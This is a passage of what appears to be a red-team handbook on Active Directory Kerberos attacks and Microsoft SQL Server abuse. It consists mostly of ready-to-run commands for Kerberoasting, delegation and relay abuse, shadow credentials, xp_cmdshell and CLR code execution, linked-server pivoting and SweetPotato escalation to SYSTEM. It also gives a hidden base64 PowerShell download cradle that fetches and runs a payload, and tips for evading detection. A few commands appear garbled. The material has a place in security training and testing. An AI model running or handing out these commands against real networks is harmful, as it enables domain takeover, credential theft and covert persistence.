| **Service Ticket (TGS)** | Ticket for accessing a specific service. Requested from the TGS component using a valid TGT. |
| **SPN** | Service Principal Name — unique identifier for a service instance, format `class/instance:port`. |
| **PAC** | Privilege Attribute Certificate — embedded in tickets, contains RID, group membership, and UAC data from AD. |


#### 14.1.1 Authentication Flow


| Step | Message | Description |
| --- | --- | --- |
| 1 | `AS-REQ` | Client sends principal name, realm, target service (`krbtgt`), and supported encryption types to the KDC. |
| 2 | Pre-auth | KDC requires pre-authentication (default). Client encrypts current timestamp with key derived from password (AES256 salted with username + realm). |
| 3 | `AS-REP` | KDC validates timestamp, generates TGT + logon session key. TGT encrypted with `krbtgt` hash; session key copy encrypted with principal's secret. |
| 4 | `TGS-REQ` | Client sends target SPN, TGT, and authenticator (encrypted with logon session key) to request a service ticket. |
| 5 | `TGS-REP` | KDC decrypts TGT, recovers session key, validates authenticator, returns service ticket + service session key. PAC copied from TGT into service ticket. |
| 6 | `AP-REQ` | Client presents service ticket + authenticator (encrypted with service session key) to the target service. |
| 7 | `AP-REP` | Service decrypts ticket with its own secret, validates authenticator. If mutual auth requested, re-encrypts timestamp and returns it. |


The KDC does not validate whether the principal has access to the requested service. Authorization is handled by the service itself (e.g., DACL checks on file shares). When PAC validation is enforced, the service sends an RPC call to the KDC to verify the PAC signature; a forged PAC will cause access denial.


### 14.2 Kerberoasting


Service accounts with **SPNs** registered in AD have their service tickets partially encrypted with a key derived from the account's password. **Kerberoasting** requests TGS tickets for these accounts and cracks the encrypted portion offline to recover plaintext passwords.


#### Methodology


- [ ] Enumerate domain users with SPNs set

```powershell
execute-assembly C:\Tools\ADSearch\ADSearch\bin\Release\ADSearch.exe --search "(&(objectCategory=user)(servicePrincipalName=*))" --attributes cn,servicePrincipalName,samAccountName
```

- [ ] Roast a specific account (avoids honeypot detection)

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe kerberoast /user:[svc-account] /nowrap
```

- [ ] Crack the hash offline

```bash
hashcat -a 0 -m 13100 hashes rockyou.txt
```


#### OPSEC


- Roasting all SPNs hits honeypot accounts — generates `4769` events for fake services that are never legitimately accessed.
- Enumerate candidates first and roast selectively by `/user` parameter to minimize detection surface.


### 14.3 AS-REP Roasting


Accounts with Kerberos **pre-authentication disabled** (`DONT_REQUIRE_PREAUTH`, UAC flag `4194304`) allow anyone to request an AS-REP without proving knowledge of the password. The `EncASRepPart` of the reply can be cracked offline. This misconfiguration is common on accounts associated with Linux systems.


#### Methodology


- [ ] Find accounts with pre-auth disabled

```powershell
execute-assembly C:\Tools\ADSearch\ADSearch\bin\Release\ADSearch.exe --search "(&(objectCategory=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))" --attributes cn,distinguishedname,samaccountname
```

- [ ] Request the AS-REP for the target user

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asreproast /user:squid_svc /nowrap
```

- [ ] Crack the hash offline

```bash
hashcat -a 0 -m 18200 hashes rockyou.txt
```


#### OPSEC


- Generates event `4768` with RC4 encryption (`0x17`) and pre-auth type `0` — both anomalous in modern environments.


### 14.4 Unconstrained Delegation


**Unconstrained delegation** was the first delegation type, introduced in Windows 2000. When enabled via the `TRUSTED_FOR_DELEGATION` flag on a computer object, the KDC sets `ok-as-delegate` in the TGS-REP. The client then includes a copy of the user's TGT in the AP-REQ, and the server caches it in memory for future use.


Compromising a host with unconstrained delegation grants access to every cached TGT, enabling impersonation of those users to any service in the domain. Domain controllers always have unconstrained delegation enabled. the Active Directory delegation tab with unconstrained delegation selected.


#### Methodology


- [ ] Find computers with unconstrained delegation

```powershell
beacon> ldapsearch (&(samAccountType=805306369)(userAccountControl:1.2.840.113556.1.4.803:=524288)) --attributes samaccountname
```

- [ ] Monitor for incoming TGTs on the compromised host

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe monitor /interval:10 /nowrap
```

- [ ] Force a target computer to authenticate (remote auth trigger)

```powershell
execute-assembly C:\Tools\SharpSystemTriggers\SharpSpoolTrigger\bin\Release\SharpSpoolTrigger.exe [dc] [target]
```

- [ ] Extract the captured TGT and inject into a new logon session

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe /domain:[DOMAIN] /username:[user] /password:[password] /ticket:<base64-ticket>
```

- [ ] Steal the token and access resources

```powershell
beacon> steal_token <PID>
beacon> ls \\[dc]\c$
```

- [ ] Terminate the Rubeus monitor job

```powershell
beacon> jobs
beacon> jobkill <JID>
```


#### OPSEC


- Remote auth triggers (SpoolSample, PetitPotam) generate authentication traffic from the target to the listener host — run the trigger as a standard domain user in a medium-integrity context.
- Computer account TGTs cannot directly access `C$` because machine accounts lack remote local admin to themselves — use the S4U2self computer takeover technique (section 14.7) instead.


### 14.5 Constrained Delegation


**Constrained delegation** (S4U extension, Server 2003+) restricts delegation to specific SPNs listed in the `msDS-AllowedToDelegateTo` attribute of the delegating account. It uses two sub-protocols: **S4U2proxy** (obtain a service ticket to a back-end service on behalf of a user) and **S4U2self** (obtain a service ticket to itself on behalf of a user, for protocol transition). the constrained delegation configuration in the AD delegation tab.


| Mode | UAC Flag | Behavior |
| --- | --- | --- |
| Kerberos only (default) | None extra | S4U2proxy uses user's cached service ticket. Cannot freely choose impersonation target. |
| Protocol transition | `TRUSTED_TO_AUTH_FOR_DELEGATION` (16777216) | S4U2self returns forwardable ticket, enabling impersonation of any user via S4U2proxy. |


#### Methodology


- [ ] Find computers configured for constrained delegation

```powershell
beacon> ldapsearch (&(samAccountType=805306369)(msDS-AllowedToDelegateTo=*)) --attributes samAccountName,msDS-AllowedToDelegateTo
```

- [ ] Check if protocol transition is enabled (bitwise AND with UAC value)

```powershell
[System.Convert]::ToBoolean(16781312 -band 16777216)
```

- [ ] Extract or request a TGT for the delegating computer account

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe dump /luid:0x3e4 /service:krbtgt /nowrap
```

- [ ] With protocol transition — perform S4U (impersonate any user)

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe s4u /user:[target]$ /msdsspn:cifs/[file-server] /ticket:<base64-tgt> /impersonateuser:Administrator /nowrap
```

- [ ] Without protocol transition — use a captured front-end service ticket directly with `/tgs`

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe s4u /user:[target]$ /msdsspn:cifs/[file-server] /tgs:<base64-service-ticket> /ticket:<base64-tgt> /nowrap
```

- [ ] Inject the final service ticket and access the target

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe /domain:[DOMAIN] /username:[user] /password:[password] /ticket:<base64-ticket>
beacon> steal_token <PID>
beacon> ls \\[file-server]\c$
```


#### OPSEC


- Always use the FQDN in `/msdsspn` — short names cause `ERROR_LOGON_FAILURE` (1326).
- Without protocol transition, you are limited to users who have cached service tickets on the front-end service — you cannot freely impersonate arbitrary users.


### 14.6 Service Name Substitution


The `sname` field in a Kerberos service ticket is not encrypted and not included in the ticket's checksum. An adversary can overwrite it to swap one service for another (e.g., `TIME/PC1` to `CIFS/PC1`), as long as both SPNs run under the same account. This works because both services share the same decryption key.


This technique is valuable when constrained delegation targets a non-useful SPN (e.g., `TIME`). The Rubeus `/altservice` parameter automates the substitution and accepts comma-separated values for multiple tickets.


#### Methodology


- [ ] Identify a constrained delegation entry with a non-useful SPN

```powershell
beacon> ldapsearch (&(samAccountType=805306369)(msDS-AllowedToDelegateTo=*)) --attributes samAccountName,msDS-AllowedToDelegateTo
```

- [ ] Perform S4U with `/altservice` to substitute the SPN (protocol transition assumed)

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe s4u /user:[target]$ /msdsspn:time/[dc] /altservice:cifs /ticket:<base64-tgt> /impersonateuser:Administrator /nowrap
```

- [ ] Inject the substituted ticket and verify access

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe /domain:[DOMAIN] /username:[user] /password:[password] /ticket:<base64-ticket>
beacon> steal_token <PID>
beacon> ls \\[dc]\c$
```


#### OPSEC


- Substitution only works when both the original and target SPN run under the same principal — you cannot cross account boundaries (e.g., `HTTP/PC1` to `CIFS/PC2`).
- Use `/altservice:cifs,host,http` to generate multiple tickets for different services in one pass.


### 14.7 S4U2self Computer Takeover


When you obtain a computer's TGT (e.g., via unconstrained delegation or remote auth triggers), you cannot directly access its `C$` share because machine accounts lack remote admin privileges to themselves. The **S4U2self computer takeover** technique uses the computer's TGT to request a service ticket to itself on behalf of a privileged user, then substitutes the SPN to a useful service like CIFS.


This technique was published by Elad Shamir and merged into Rubeus by Charlie Clark via the `/self` parameter.


#### Methodology


- [ ] Capture or extract the target computer's TGT (e.g., via Rubeus monitor on an unconstrained delegation host)

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe monitor /interval:5 /nowrap
```

- [ ] Force the target to authenticate (if needed)

```powershell
execute-assembly C:\Tools\SharpSystemTriggers\SharpSpoolTrigger\bin\Release\SharpSpoolTrigger.exe [dc] [target]
```

- [ ] Perform S4U2self with `/self` and `/altservice` to get a usable ticket as a domain admin

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe s4u /impersonateuser:Administrator /self /altservice:cifs/[dc] /ticket:<base64-computer-tgt> /nowrap
```

- [ ] Inject the ticket and verify access

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe /domain:[DOMAIN] /username:[user] /password:[password] /ticket:<base64-ticket>
beacon> steal_token <PID>
beacon> ls \\[dc]\c$
```


#### OPSEC


- The S4U2self request appears as a legitimate Kerberos operation from the computer account — blends with normal domain traffic.
- The `/altservice` swap works because CIFS runs as the computer account (SYSTEM), sharing the same key as the S4U2self ticket.


### 14.8 Resource-Based Constrained Delegation


**RBCD** (Windows 2012+) reverses the delegation model: the back-end service controls which front-end principals can delegate to it, via the `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute. Modifying this attribute only requires `WriteProperty` (or broader rights like `GenericAll`, `GenericWrite`, `WriteDacl`) on the computer object — no `SeEnableDelegationPrivilege` needed.


| Prerequisite | Details |
| --- | --- |
| Write access to `msDS-AllowedToActOnBehalfOfOtherIdentity` | Via direct ACE (GUID `3f78c3e5-f79a-46bd-a0b8-9d18116ddc79`), or broader rights on the computer object. |
| Control of a principal with an SPN | Existing computer account (SYSTEM access), kerberoasted service account, or a new machine account (default `msDS-MachineAccountQuota` is 10). |


#### Methodology


- [ ] Find principals with write access to the RBCD attribute on computers

```powershell
Get-DomainComputer -Server [team-server-ip] -Credential $Cred | Get-DomainObjectAcl -Server [team-server-ip] -Credential $Cred | ? { $_.ObjectAceType -eq '3f78c3e5-f79a-46bd-a0b8-9d18116ddc79' -and $_.ActiveDirectoryRights -Match 'WriteProperty' } | select ObjectDN,SecurityIdentifier
```

- [ ] Resolve the SID to identify the group or user

```powershell
Get-ADGroup -Filter 'objectsid -eq "S-1-5-21-..."' -Server [team-server-ip] -Credential $Cred
```

- [ ] Check current RBCD entries on the target

```powershell
Get-ADComputer -Identity '[file-server]' -Properties PrincipalsAllowedToDelegateToAccount -Server [team-server-ip] -Credential $Cred | select Name,PrincipalsAllowedToDelegateToAccount
```

- [ ] Add a controlled computer account to the RBCD attribute (preserve existing entries)

```powershell
$ws1 = Get-ADComputer -Identity '[target]' -Server [team-server-ip] -Credential $Cred
$wkstn1 = Get-ADComputer -Identity '[target]' -Server [team-server-ip] -Credential $Cred
Set-ADComputer -Identity '[file-server]' -PrincipalsAllowedToDelegateToAccount $ws1,$wkstn1 -Server [team-server-ip] -Credential $Cred
```

- [ ] Extract or request a TGT for the controlled principal

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe dump /luid:0x3e7 /service:krbtgt /nowrap
```

- [ ] Perform S4U to obtain a service ticket to the target as a privileged user

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe s4u /user:[TARGET]$ /impersonateuser:Administrator /msdsspn:cifs/[file-server] /ticket:<base64-tgt> /nowrap
```

- [ ] Inject the ticket and access the target

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe /domain:[DOMAIN] /username:[user] /password:[password] /ticket:<base64-ticket>
beacon> steal_token <PID>
beacon> ls \\[file-server]\c$
```

- [ ] Clean up — restore the original RBCD entries

```powershell
Set-ADComputer -Identity '[file-server]' -PrincipalsAllowedToDelegateToAccount $ws1 -Server [team-server-ip] -Credential $Cred
```


#### 14.8.1 Alternative: No Existing Computer Access


If you do not control a computer account with SYSTEM access, create a fake machine account using `StandIn` (requires `msDS-MachineAccountQuota` > 0). Compute its hashes with Rubeus and request a TGT for it.


- [ ] Create a fake computer object

```powershell
execute-assembly C:\Tools\StandIn\StandIn\StandIn\bin\Release\StandIn.exe --computer EvilComputer --make
```

- [ ] Compute hashes and request a TGT

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe hash /password:<random-password> /user:EvilComputer$ /domain:[domain]
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asktgt /user:EvilComputer$ /aes256:<hash> /nowrap
```


#### OPSEC


- Adding RBCD entries modifies the target's AD object — revert changes immediately after use.
- Also check for `GenericWrite` and `GenericAll` on computer objects, not only the specific `WriteProperty` on `msDS-AllowedToActOnBehalfOfOtherIdentity`.
- The `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute stores raw binary security descriptors — property collection types must match (all computer or all user accounts).


### 14.9 Shadow Credentials


The **Key Trust** model allows Kerberos pre-authentication using asymmetric keys stored in a principal's `msDS-KeyCredentialLink` attribute. If you have write access to this attribute on a user or computer object, you can add a new key pair and use it to request a TGT — the "shadow credentials" attack. This is a DACL-based abuse, similar to RBCD.


#### Methodology


- [ ] List existing keys on the target (for cleanup reference)

```powershell
execute-assembly C:\Tools\Whisker\Whisker\bin\Release\Whisker.exe list /target:[dc]$
```

- [ ] Add a new key pair to the target

```powershell
execute-assembly C:\Tools\Whisker\Whisker\bin\Release\Whisker.exe add /target:[dc]$
```

- [ ] Request a TGT using the certificate and password output by Whisker

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asktgt /user:[dc]$ /certificate:<base64-cert> /password:"<generated-password>" /enctype:aes256 /nowrap
```

- [ ] Use S4U2self to obtain a usable service ticket (same technique as section 14.7)

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe s4u /impersonateuser:Administrator /self /altservice:cifs/[dc] /user:[dc]$ /ticket:<base64-tgt> /nowrap
```

- [ ] Clean up — remove only your added key by device ID

```powershell
execute-assembly C:\Tools\Whisker\Whisker\bin\Release\Whisker.exe list /target:[dc]$
execute-assembly C:\Tools\Whisker\Whisker\bin\Release\Whisker.exe remove /target:[dc]$ /deviceid:<your-device-id>
```


#### OPSEC


- Do not use Whisker's `clear` command if keys already existed — it removes all entries and breaks legitimate passwordless authentication.
- Shadow credentials do not require creating a fake computer account, making them less noisy than RBCD in environments with `msDS-MachineAccountQuota` monitoring.
- Requires AD CS or Key Trust to be configured in the environment for PKINIT to function.


### 14.10 Kerberos Relay Attacks


**Kerberos relay** exploits the fact that services running under the same computer account share the same secret key. An attacker starts a malicious RPC server that forces connecting clients to authenticate via Kerberos with an attacker-chosen SPN, then relays the resulting AP-REQ to a different service on the same host (e.g., from `HOST/DC` to `LDAP/DC`). This enables local privilege escalation on domain-joined hosts by modifying the computer's AD object via LDAP.


This attack is blocked when LDAP signing or channel binding is enforced, but these are disabled by default. The **KrbRelay** tool (cube0x0) handles the relay; the LPE is achieved via RBCD or shadow credentials.


#### 14.10.1 Via RBCD


- [ ] Create a fake computer account and note its SID

```powershell
execute-assembly C:\Tools\StandIn\StandIn\StandIn\bin\Release\StandIn.exe --computer EvilComputer --make
```

- [ ] Find a suitable port for the OXID resolver

```powershell
execute-assembly C:\Tools\KrbRelay\CheckPort\bin\Release\CheckPort.exe
```

- [ ] Run KrbRelay to relay authentication and write the RBCD entry

```powershell
execute-assembly C:\Tools\KrbRelay\KrbRelay\bin\Release\KrbRelay.exe -spn ldap/[dc] -clsid 90f18417-f0f1-484e-9d3c-59dceee5dbd8 -rbcd <EvilComputer-SID> -port <port>
```

- [ ] Request a TGT for the fake computer, then S4U for a HOST ticket

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asktgt /user:EvilComputer$ /aes256:<hash> /nowrap
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe s4u /user:EvilComputer$ /impersonateuser:Administrator /msdsspn:host/[target] /ticket:<base64-tgt> /ptt
```

- [ ] Elevate via the Service Control Manager

```powershell
elevate svc-exe-krb tcp-local
```


#### 14.10.2 Via Shadow Credentials


- [ ] Run KrbRelay with the `-shadowcred` parameter

```powershell
execute-assembly C:\Tools\KrbRelay\KrbRelay\bin\Release\KrbRelay.exe -spn ldap/[dc] -clsid 90f18417-f0f1-484e-9d3c-59dceee5dbd8 -shadowcred -port <port>
```

- [ ] Request a TGT using the certificate output by KrbRelay

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asktgt /user:WKSTN-2$ /certificate:<base64-cert> /password:"<password>" /enctype:aes256 /nowrap
```

- [ ] S4U2self for a HOST ticket, then elevate

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe s4u /impersonateuser:Administrator /self /altservice:host/[target] /user:[target]$ /ticket:<base64-tgt> /ptt
elevate svc-exe-krb tcp-local
```


#### OPSEC


- KrbRelay uses the BouncyCastle Crypto package, making the assembly exceed Beacon's default task size (1 MB). Increase with `set tasks_max_size "2097152";` in the C2 profile, then restart the team server and regenerate payloads.
- If running RBCD and shadow credential attacks back-to-back, allow time for clock sync or reboot the target to avoid `0x800706D3` errors.
- Shadow credentials via relay do not require a fake computer account — fewer artifacts to clean up.


### 14.11 Lateral Movement Service Tickets


Delegation attacks demonstrated in this chapter default to CIFS tickets for proof-of-concept, but different lateral movement techniques require different service tickets. The table below maps services to the required SPNs.


| Service | Description | Required SPN(s) |
| --- | --- | --- |
| **SMB** | Remote filesystem access — view, upload, delete files | `CIFS` |
| **PsExec** | Binary execution via Service Control Manager | `CIFS` |
| **WinRM** | Windows Remote Management | `HTTP` |
| **WMI** | Remote process execution (e.g., `process call create`) | `RPCSS`, `HOST`, `RestrictedKrbHost` |
| **RDP** | Remote Desktop Protocol | `TERMSRV`, `HOST` |
| **MSSQL** | SQL database access | `MSSQLSvc` |


Use the `/altservice` parameter in Rubeus to substitute the SPN in the final ticket to match the target lateral movement technique. Multiple SPNs can be specified as a comma-separated list (e.g., `/altservice:cifs,host,http`).


## 15. Microsoft SQL Server


Microsoft SQL Server is a relational database management system common in Windows environments. Beyond data theft opportunities, SQL servers present a large attack surface for code execution, privilege escalation, lateral movement, and persistence.


Tools for interacting with MS SQL include **SQL-BOF**, **SQLRecon**, **PowerUpSQL**, `sqlcmd`, HeidiSQL, and SSMS. This chapter focuses on SQL-BOF, but any tool that supports the same operations will work.


### 15.1 Enumeration


SQL Server instances can be discovered by querying for SPNs that support Kerberos authentication. This reveals hostnames, instance names, and the service accounts running them. If Kerberos is not configured, a port scan for 1433/TCP is a suitable fallback.


| Method | When to Use | Details |
| --- | --- | --- |
| SPN query | Kerberos configured | Search for `MSSQLSvc*` SPNs via LDAP |
| Port scan | No Kerberos SPNs | Scan for `1433/TCP` |
| UDP 1434 | SQLBrowser running | Returns server name, instance, version without any role |


#### Methodology


- [ ] Enumerate SQL instances via SPN search

```bash
beacon> ldapsearch (&(samAccountType=805306368)(servicePrincipalName=MSSQLSvc*)) --attributes name,samAccountName,servicePrincipalName
```

- [ ] Fallback port scan for SQL servers

```bash
beacon> portscan [ip]/23 1433 arp 1024
```

- [ ] Query SQLBrowser for minimal instance info (no role required)

```bash
beacon> [sql-target]434udp [ip]
```

- [ ] Gather detailed server info (requires public role)

```bash
beacon> sql-info [sql-target]
```

- [ ] Check current user roles and permissions

```bash
beacon> sql-whoami [sql-target]
```


#### OPSEC


- SPN queries generate LDAP traffic to the DC — normal for domain-joined hosts, anomalous from workstations that do not typically query for SQL SPNs.
- Port scanning is noisy — use targeted scans against known subnets rather than broad sweeps.


### 15.2 Data Hunting


With at least the **public** role, you can query databases, tables, and columns to hunt for sensitive data. SQL-BOF provides purpose-built commands for this workflow.


| Command | Purpose |
| --- | --- |
| `sql-query` | Execute arbitrary SQL queries |
| `sql-databases` | List available databases |
| `sql-tables` | List tables in a given database |
| `sql-columns` | List columns in a given table |
| `sql-search` | Search for columns containing a keyword |


#### Methodology


- [ ] Run an arbitrary query

```bash
beacon> sql-query [sql-target] "SELECT @@SERVERNAME"
```

- [ ] List databases, then drill into tables and columns

```bash
beacon> sql-databases [sql-target]
beacon> sql-tables [sql-target] <database>
beacon> sql-columns [sql-target] <database> <table>
```

- [ ] Search for columns matching a keyword (e.g., password, credit, SSN)

```bash
beacon> sql-search [sql-target] <database> <keyword>
```


### 15.3 Impersonation


**SQL impersonation** (context switching) allows a user to assume the permissions of another SQL principal without knowing their password. If `IMPERSONATE` is granted on a privileged account (e.g., the service account), any user with that permission inherits those privileges.


#### Methodology


- [ ] Discover impersonation grants

```sql
SELECT * FROM sys.server_permissions WHERE permission_name = 'IMPERSONATE';
```

- [ ] Resolve principal IDs to names

```sql
SELECT name, principal_id, type_desc, is_disabled FROM sys.server_principals;
```

- [ ] Execute a query as the impersonated principal

```sql
EXECUTE AS login = '[DOMAIN]\[svc-account]'; SELECT SYSTEM_USER;
EXECUTE AS login = '[DOMAIN]\[svc-account]'; SELECT IS_SRVROLEMEMBER('sysadmin');
```


#### OPSEC


- `EXECUTE AS` generates audit events if SQL Server Audit is enabled — check audit configuration before use.


### 15.4 Code Execution


With **sysadmin** privileges on a SQL instance, several techniques allow OS-level command execution. All are disabled by default and must be enabled first. The three primary methods are `xp_cmdshell`, OLE Automation Procedures, and SQL CLR assemblies.


| Technique | Returns Output | Enable Command | Disable Command |
| --- | --- | --- | --- |
| `xp_cmdshell` | Yes | `sql-enablexp` | `sql-disablexp` |
| OLE Automation | No | `sql-enableole` | `sql-disableole` |
| SQL CLR | No | `sql-enableclr` | `sql-disableclr` |


#### 15.4.1 xp_cmdshell


The `xp_cmdshell` stored procedure spawns a Windows command shell and passes a string for execution. It is the only technique that returns output as rows of text. Commands run under the context of the SQL service account.


- [ ] Check if `xp_cmdshell` is enabled

```bash
beacon> sql-query [sql-target] "SELECT name,value FROM sys.configurations WHERE name = 'xp_cmdshell'"
```

- [ ] Enable `xp_cmdshell` (value 0 = disabled)

```bash
beacon> sql-enablexp [sql-target]
```

- [ ] Execute a command via `xp_cmdshell`

```bash
beacon> sql-xpcmd [sql-target] "hostname && whoami"
```

- [ ] Disable `xp_cmdshell` after use

```bash
beacon> sql-disablexp [sql-target]
```


#### 15.4.2 OLE Automation


**OLE Automation Procedures** allow a SQL server to interact with COM objects. The `sql-olecmd` BOF uses `WScript.Shell` to run shell commands. OLE cannot return output, so it is limited to executing one-liners.


| Stored Procedure | Purpose |
| --- | --- |
| `sp_OACreate` | Create an instance of an OLE object |
| `sp_OAMethod` | Call a method of an OLE object |
| `sp_OADestroy` | Destroy a created OLE object |
| `sp_OAGetProperty` | Get a property value of an OLE object |
| `sp_OASetProperty` | Set a property of an OLE object |


- [ ] Check if OLE Automation is enabled

```bash
beacon> sql-query [sql-target] "SELECT name,value FROM sys.configurations WHERE name = 'Ole Automation Procedures'"
```

- [ ] Enable OLE Automation

```bash
beacon> sql-enableole [sql-target]
```

- [ ] Execute a command via OLE

```bash
beacon> sql-olecmd [sql-target] "cmd /c powershell -w hidden -nop -enc [BASE64]"
```

- [ ] Disable OLE Automation after use

```bash
beacon> sql-disableole [sql-target]
```


#### 15.4.3 SQL CLR Assemblies


**SQL CLR** integrates the .NET Framework into SQL Server, allowing stored procedures written in C# or VB.NET. A compiled assembly can contain arbitrary code — from process spawning to full shellcode injection via P/Invoke.


| Requirement | Detail |
| --- | --- |
| Class | `public partial class StoredProcedures` |
| Attribute | `[SqlProcedure]` on the method |
| Return type | `void` (must be static) |
| Capabilities | Arbitrary C# code: P/Invoke, shellcode injection, process creation |


- [ ] Check if SQL CLR is enabled

```bash
beacon> sql-query [sql-target] "SELECT value FROM sys.configurations WHERE name = 'clr enabled'"
```

- [ ] Enable SQL CLR

```bash
beacon> sql-enableclr [sql-target]
```

- [ ] Load and execute the CLR assembly

```bash
beacon> sql-clr [sql-target] C:\Users\[user]\source\repos\ClassLibrary1\bin\Release\ClassLibrary1.dll MyProcedure
```

- [ ] Link to the resulting Beacon

```bash
beacon> link [sql-target] [pipe-name]
```

- [ ] Disable SQL CLR after use

```bash
beacon> sql-disableclr [sql-target]
```


#### 15.4.4 Payload Delivery via Reverse Port Forward


SQL servers are often network-restricted and cannot reach external hosts. Use a reverse port forward through an existing Beacon to tunnel payload delivery. Encode the download cradle as a base64 PowerShell command to avoid quoting issues.


- [ ] Create a reverse port forward and firewall rule on the pivot host

```bash
beacon> rportfwd 8080 127.0.0.1 80
```

- [ ] Generate the base64-encoded download cradle

```powershell
$cmd = 'iex (new-object net.webclient).downloadstring("http://pivot-host:8080/b")'
[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd))
```

- [ ] Execute the encoded payload via OLE or `xp_cmdshell`

```bash
beacon> sql-olecmd [sql-target] "cmd /c powershell -w hidden -nop -enc [BASE64]"
```


#### OPSEC


- Enabling `xp_cmdshell`, OLE, or CLR changes `sys.configurations` — always restore the original value after use.
- `xp_cmdshell` spawns `cmd.exe` as a child of `sqlservr.exe` — highly detectable by EDR process-tree analysis.
- CLR assemblies are registered in `sys.trusted_assemblies` and `sys.assemblies` — forensic artifacts persist until cleaned up.
- OLE creates and destroys COM objects with randomized names — less visible than `xp_cmdshell` but still generates process creation events.


### 15.5 Linked Servers


**SQL Server links** connect one instance to external data sources, including other SQL servers (potentially across domains, forests, or cloud boundaries). Links can be abused for lateral movement when the link is configured with privileged credentials.


The security context on the linked server depends on link configuration. Links may use hardcoded local credentials (e.g., `sa`), hardcoded domain credentials, or inherit the current session context. A link configured with `sa` grants sysadmin on the remote server regardless of privileges on the originating server.


#### Methodology


- [ ] Enumerate linked servers

```bash
beacon> sql-links [sql-target]
```

- [ ] Check your identity and roles on the linked server

```bash
beacon> sql-whoami [sql-target] "" [linked-sql-target]
```

- [ ] Execute a query on the linked server

```bash
beacon> sql-query [sql-target] "SELECT @@SERVERNAME" "" [linked-sql-target]
```

- [ ] Check RPC Out status (required to call stored procedures on the link)

```bash
beacon> sql-checkrpc [sql-target]
```

- [ ] Enable RPC Out on the link if disabled

```bash
beacon> sql-enablerpc [sql-target] [linked-sql-target]
```

- [ ] Enable execution features and get code execution across the link

```bash
beacon> sql-enableclr [sql-target] "" [linked-sql-target]
beacon> sql-clr [sql-target] C:\path\to\assembly.dll MyProcedure "" [linked-sql-target]
```


#### 15.5.1 Alternative Link Query Syntax


Queries across links can also use `OPENQUERY` or the `AT` syntax. `OPENQUERY` requires double quotes for the server name and single quotes for the query. The `AT` syntax requires square brackets around the server name.


- [ ] Query via OPENQUERY

```sql
SELECT * FROM OPENQUERY("[sql-target]", 'select @@servername');
```

- [ ] Enable xp_cmdshell via AT syntax (requires RPC Out)

```sql
EXEC('sp_configure ''show advanced options'', 1; reconfigure;') AT [[sql-target]]
EXEC('sp_configure ''xp_cmdshell'', 1; reconfigure;') AT [[sql-target]]
```

- [ ] Execute xp_cmdshell on a linked server via OPENQUERY

```sql
SELECT * FROM OPENQUERY("[sql-target]", 'select @@servername; exec xp_cmdshell ''powershell -w hidden -enc [BASE64]''')
```


#### OPSEC


- Enabling RPC Out modifies the link configuration — revert after use.
- Link traversal may cross domain or forest boundaries — the target may have different monitoring controls.
- A user with only `public` on the first server can inherit `sysadmin` on a linked server if the link is configured with privileged credentials — this is a common misconfiguration to look for.


### 15.6 Privilege Escalation


SQL Server service accounts (e.g., `NT Service\MSSQLSERVER`) are local virtual accounts with limited local privileges by design. However, they often hold **SeImpersonatePrivilege**, which allows impersonation of tokens obtained through authentication. This applies to other service accounts as well, such as IIS application pool identities.


Tools like **SweetPotato** exploit this by creating a named pipe, coercing a SYSTEM process to connect, impersonating its token, and spawning an arbitrary process as SYSTEM.


| Privilege | Description | Exploitable With |
| --- | --- | --- |
| `SeImpersonatePrivilege` | Impersonate a client after authentication | SweetPotato, PrintSpoofer, GodPotato |
| `SeAssignPrimaryTokenPrivilege` | Replace a process-level token | SweetPotato, JuicyPotato |


#### Methodology


- [ ] Confirm current identity and check token privileges

```bash
beacon> getuid
beacon> execute-assembly C:\Tools\Seatbelt\Seatbelt.exe TokenPrivileges
```

- [ ] Upload a payload to a writable directory

```bash
beacon> cd C:\Windows\ServiceProfiles\MSSQLSERVER\AppData\Local\Microsoft\WindowsApps
beacon> upload C:\Payloads\tcp-local_x64.exe
```

- [ ] Execute SweetPotato to escalate to SYSTEM

```bash
beacon> execute-assembly C:\Tools\SweetPotato\bin\Release\SweetPotato.exe -p "C:\Windows\ServiceProfiles\MSSQLSERVER\AppData\Local\Microsoft\WindowsApps\tcp-local_x64.exe"
```

- [ ] Connect to the resulting SYSTEM Beacon

```bash
beacon> connect localhost 1337
```


#### OPSEC


